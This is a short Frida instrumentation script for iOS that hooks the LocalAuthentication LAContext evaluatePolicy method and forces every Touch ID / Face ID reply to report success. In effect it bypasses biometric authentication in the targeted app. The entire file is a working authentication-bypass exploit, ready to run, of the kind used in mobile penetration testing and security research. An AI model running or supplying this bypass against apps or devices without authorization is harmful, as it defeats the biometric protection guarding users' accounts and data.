/*
 * iOS biometric (Touch ID / Face ID) prompt bypass.
 * Hooks LAContext evaluatePolicy:localizedReason:reply: and rewrites the
 * reply block invocation to success=true.
 * Adapted from yazgx97/frida-ios-hook (frida-scripts/ios-biometric-bypass.js).
 * Target: iOS (LocalAuthentication)
 * Tested: Frida 16+
 */
"use strict";

if (!ObjC.available) {
    console.log("[-] Objective-C runtime not available.");
} else {
    try {
        const LAContext = ObjC.classes.LAContext;
        const method = LAContext && LAContext["- evaluatePolicy:localizedReason:reply:"];
        if (!method) {
            console.log("[-] LAContext evaluatePolicy:localizedReason:reply: not found.");
        } else {
            Interceptor.attach(method.implementation, {
                onEnter(args) {
                    console.log("[bio] evaluatePolicy:localizedReason:reply: called");
                    try {
                        const block = new ObjC.Block(args[4]);
                        const original = block.implementation;
                        block.implementation = function (success, error) {
                            console.log("[bio] forcing reply success=TRUE");
                            return original(true, null);
                        };
                    } catch (e) {
                        console.log("[-] block hook failed: " + e.message);
                    }
                }
            });
            console.log("[*] Biometric bypass installed.");
        }
    } catch (e) {
        console.log("[-] install failed: " + e.message);
    }
}
